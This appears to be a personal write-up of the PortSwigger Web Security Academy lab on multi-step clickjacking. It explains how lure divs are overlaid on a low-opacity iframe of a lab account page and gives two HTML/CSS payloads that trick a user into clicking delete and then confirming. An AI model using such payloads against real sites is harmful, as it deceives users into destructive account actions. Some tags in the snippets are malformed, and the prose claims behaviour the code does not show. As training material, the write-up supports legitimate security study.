---
title: "Multi-Step Clickjacking | PortSwigger"
description: >-
  Multi-Step Clickjacking notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-pointer
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Multi-Step Clickjacking

### Multistep Clickjacking

{% embed URL="https://portswigger.net/web-security/clickjacking/lab-multistep" %}

**Objective:** fool the user to click on the  Delete account  button and then confirm the confirmation dialog by clicking successively on two lures: **"Click me first"** then **"Click me next"**.

**Credentials provided to connect to the account (lab):** `wiener:peter`

* The page contains a **remove account** button followed by a confirmation box ("Are you sure?") — so you have to trigger two successive actions.

<figure><img src="../../.gitbook/assets/image (354).png" alt=""><figcaption></figcaption></figure>

* The idea is to superimpose two clickable areas (div lures) over a `iframe` pointing to the `/my-account` page: the first target is the **Delete account** button, the second target is the confirmation button which then appears.

<figure><img src="../../.gitbook/assets/image (355).png" alt="" width="563"><figcaption></figcaption></figure>

* We make the iframe semi-transparent (or low opacity) so that the user sees the lure but actually clicks on the elements of the targeted page.

```html
<style>
iframe{
height: 700px;
opacity: 0.1;
}
.first{
position: absolute;
top: 500px;
left: 100px;
}
.next{
position: absolute;
top: 500px;
left: 200px;
}

</style>

<div class="first" Click me first</div>
<div class="next" Click me next</div>
<iframe src="https://0a23007b030f8bc780c8179e00450062.web-security-academy.net/my-account"</iframe>
```

<figure><img src="../../.gitbook/assets/image (357).png" alt="" width="429"><figcaption></figcaption></figure>

The code below positions the iframe, places two lures and shows the second lures only after clicking on the first. `iframe` points to the `/my-account` Lab URL

```html
<style>
iframe{
height: 700px;
opacity: 0.1;
}
.first{
position: absolute;
top: 500px;
left: 100px;
}
.next{
position: absolute;
top: 310px;
left: 110px;
}

</style>

<div class="first"> Click me first</div>
<div class="next">Click me next</div>
<iframe src="https://0a23007b030f8bc780c8179e00450062.web-security-academy.net/my-account"</iframe>
```

<figure><img src="../../.gitbook/assets/image (358).png" alt="" width="337"><figcaption></figcaption></figure>
